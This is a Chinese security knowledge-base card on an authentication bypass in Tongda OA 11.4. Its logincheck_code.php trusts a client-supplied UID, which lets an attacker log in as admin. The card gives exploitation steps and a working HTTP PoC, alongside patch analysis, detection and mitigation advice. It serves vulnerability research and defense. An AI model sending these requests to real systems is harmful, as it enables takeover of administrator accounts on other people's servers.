---
id: web-generic-auth-tongda-oa-logincheck-code-uid-arbitrary-login
title: 通达OA logincheck_code.php 直接信任 POST UID：自助获取 CODEUID 后为任意用户（UID=1 即 admin）签发登录会话
type: scenario
domain: web
path: web/generic/auth
technique: tongda-oa-logincheck-code-post-uid-session-issuance
tags:
- web
- auth-bypass
- session
- php
- tongda
- oa
- arbitrary-login
cve: []
severity: critical
confidence: high
affected_versions: 11.4.200323（原文复现版本；原文以 11.5.200417 补丁 diff 对比确认修复）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1002
  verified_at: '2026-11-22T02:13:53+08:00'
  notes: 已对照原文与 12 张图核对：GET login_code.php 返回 image/png 内含 status:1/code_uid（截图 09），POST logincheck_code.php CODEUID+UID=1 得 PHPSESSID 与 status:1（截图 11），带 Cookie 访问 /general/index.php 的 loginUser 为 uid:1/admin/系统管理员（截图 12）；logincheck_code.php $UID=intval($_POST UID)、仅查 CODE_LOGIN_ 缓存、按 UID 查 USER 写 SESSION 与截图 06/07 一致；补丁 $UID=0→token→redis OA:authcode:token→if ($UID != 0) 与截图 03/05 一致。版本逐字核对：11.4.200323 见正文与更新窗口截图 01；补丁版本正文写 11.4.200417 但截图 01/目录名明确 11.5.200417，卡片按截图取 11.5.200417。小瑕疵：原理段一处缓存键写作 CODE_LOGIN（截图实为 CODE_LOGIN_），不影响链路。PoC 未执行
url: /docs/web/generic/auth/web-generic-auth-tongda-oa-logincheck-code-uid-arbitrary-login/
draft: false
kb_aliases:
- 通达OA任意用户登录
- logincheck_code UID
- CODEUID
- login_code getUniqid
- 通达OA 11.4 登录绕过
- Tongda OA arbitrary login
---

## 一句话结论

通达OA `general/logincheck_code.php` 把 `$_POST["UID"]` 直接当作登录用户 ID（仅 `intval`），只校验 `CODEUID` 在服务端缓存中存在，然后按 UID 查 USER 表并直接写入 `$_SESSION["LOGIN_UID"]` 等登录态，全程不校验密码；而 `general/login_code.php` 可无认证地为任意访问者生成并缓存一个合法 `code_uid` 并随二维码/JSON 返回。攻击者先取 CODEUID、再 POST `UID=1&CODEUID=...` 即可以 admin（默认 UID=1）身份拿到已登录会话。

## 原理

- **两个公开端点**：
  - `general/login_code.php`：无 `codeuid` 或缓存不存在时调用 `getUniqid()` 生成新的 `login_codeuid`，`TD::set_cache("CODE_LOGIN_" . $login_codeuid, ..., 120)` 缓存 120 秒，并把 `{"status":1,"code_uid":"<uuid>"}` 编进二维码图片返回（响应 `Content-Type: image/png`，二维码内容即 JSON）。任何未登录访问者都能自助获取一个有效 CODEUID。
  - `general/logincheck_code.php`：`$UID = intval($_POST["UID"]); $CODEUID = $_POST["CODEUID"];` 之后用 `TD::get_cache("CODE_LOGIN_" . $CODEUID)` 检查缓存是否有该 CODEUID，为空才报"参数错误"退出。
- **核心缺陷**：CODEUID 只证明"这次扫码/验证码流程存在"，并不与任何用户身份绑定；后续 `SELECT * from USER where UID='$UID'` 用的是攻击者 POST 的 UID，查到用户后直接填充 `$_SESSION["LOGIN_UID"]/$_SESSION["LOGIN_USER_ID"]/$_SESSION["LOGIN_USER_NAME"]/$_SESSION["LOGIN_IS_ADMIN"]` 等登录态并 `Set-Cookie: PHPSESSID=...`，没有密码、验证码答案或用户关系校验。
- **为什么能打 admin**：通达OA 的 USER 表 UID 从 1 开始，UID=1 默认是 `admin`（系统管理员，原文数据库截图 USER_ID=admin/系统管理员）。因此任意攻击者都能把会话伪造成管理员，后续访问 `/general/index.php` 直接被当作已登录管理员。
- **补丁对比（原文定位方法）**：从 11.4.200323 升级到 11.5.200417 后 diff webroot（Zend 加密文件先用解密工具还原），补丁版本不再信任 POST UID，改为从 `$code_info["token"]` 出发用 redis 查 `OA:authcode:token:<token>` 得到绑定身份，并初始化 `$UID = 0` 后判断 `if ($UID != 0)`；旧版本正是缺少该绑定与零值校验。对更新点很少的应用，这种"补丁 diff 定位关键参数"的方法能快速找到漏洞点。
- **本质**：登录/验证码类功能只做了"流程状态存在性"判断，把身份字段作为客户端可控参数直接信任，且校验与身份签发之间没有绑定关系。

## 触发条件

- 通达OA 版本处于该逻辑存在的区间（原文复现 11.4.200323；对照补丁 11.5.200417 已修复）。
- 目标可从外部访问 `/general/login_code.php` 与 `/general/logincheck_code.php`（无需登录）。
- 服务端缓存组件（TD::get_cache，案例为 redis）正常，login_code.php 能生成并缓存 CODEUID。
- 知道/猜测目标用户 UID（默认 UID=1 为 admin；其它用户可从通讯录等处获得）。

## 利用步骤

1. 请求 `GET /general/login_code.php`（可带 `codeuid=` 空值），从二维码/JSON 中得到 `code_uid`（形如 `CE2B94A8-5B3F-E370-F0D1-C8B4B46BA9F9`），服务端同时已缓存该值 120 秒。
2. 在有效期内构造 `POST /general/logincheck_code.php`，body 为 `CODEUID=<code_uid>&UID=1`（`Content-Type: application/x-www-form-urlencoded`）。
3. 服务端校验 CODEUID 存在 → 按 UID=1 查 USER 表 → 写入 admin 的登录 SESSION → 响应 `Set-Cookie: PHPSESSID=...; path=/` 与 `{"status":1,"msg":"","url":"general/index.php?isIE=0"}`。
4. 携带该 Cookie 访问 `/general/index.php`，页面返回管理员登录态（`LOGIN_USER_NAME=系统管理员` 等），完成任意用户登录/越权。
5. 替换 UID 可伪造为任意已知 UID 的用户；登录后可结合通达OA 其它漏洞（文件上传、SQL 注入、反序列化）继续利用。

## PoC

```http
# 1) 取 CODEUID（响应为二维码 PNG，内容 JSON 含 code_uid）
GET /general/login_code.php HTTP/1.1
Host: target

# 2) 用任意获取的 CODEUID + UID=1 换取 admin 会话
POST /general/logincheck_code.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 52

CODEUID={CE2B94A8-5B3F-E370-F0D1-C8B4B46BA9F9}&UID=1

# 3) 响应
# HTTP/1.1 200 OK
# Set-Cookie: PHPSESSID=8hn6m5givanoic5kc2qj8ctfJh7; path=/
# {"status":1,"msg":"","url":"general/index.php?isIE=0"}

# 4) 带 Cookie 访问，已是 admin
GET /general/index.php HTTP/1.1
Host: target
Cookie: PHPSESSID=8hn6m5givanoic5kc2qj8ctfJh7
```

## 变体与关联

- 同产品其它攻击面：[[web-php-deserialization-tongda-oa-yii2-csrf-cookie-batchqueryresult-rce]]（登录后的 Yii2 反序列化链）、[[web-generic-sqli-tongda-oa-2013-entity-name-gbk-injection-php-write]]（历史版本 SQL 注入写入 PHP）。
- 同类认证缺陷模式：`web-generic-auth-sqli-admin-uid-uid-only-login` 等"UID/用户名参数直接决定登录身份"的卡；本卡的特殊点在于 CODEUID 只是流程状态凭证、与用户身份零绑定。
- 变体：CODEUID 缓存期 120 秒内可重复使用；若目标缓存实现为 redis 且键前缀暴露，也可直接构造/枚举 CODEUID；UID 可换任意用户实现定向冒充。
- 边界：补丁版本从 token 绑定的服务端身份取 UID 且校验非 0，本链失效；logincheck_code.php 被移除或被 WAF 拦截时不可用；目标改过默认管理员 UID 时需先枚举 UID。

## 检测与防御

- 修复：升级到 11.5.200417 及以上；临时处置可备份后从 webroot 移除 `logincheck_code.php`，或用 WAF/网关禁止外部访问 `general/logincheck_code.php`。
- 设计：登录/验证码校验只做状态判断，身份必须来自服务端绑定的凭证（token→用户），不得由客户端 POST 参数指定；对验证码/扫码流程票据做一次性与用户绑定。
- 检测：访问日志中短时间内 `login_code.php`（取 code_uid）后紧跟 `logincheck_code.php` 且 `UID` 参数为 1 或不存在于正常业务；同一 IP 多 UID 尝试；无密码登录成功的管理员会话（登录审计缺少认证事件）；二维码接口异常高频访问。
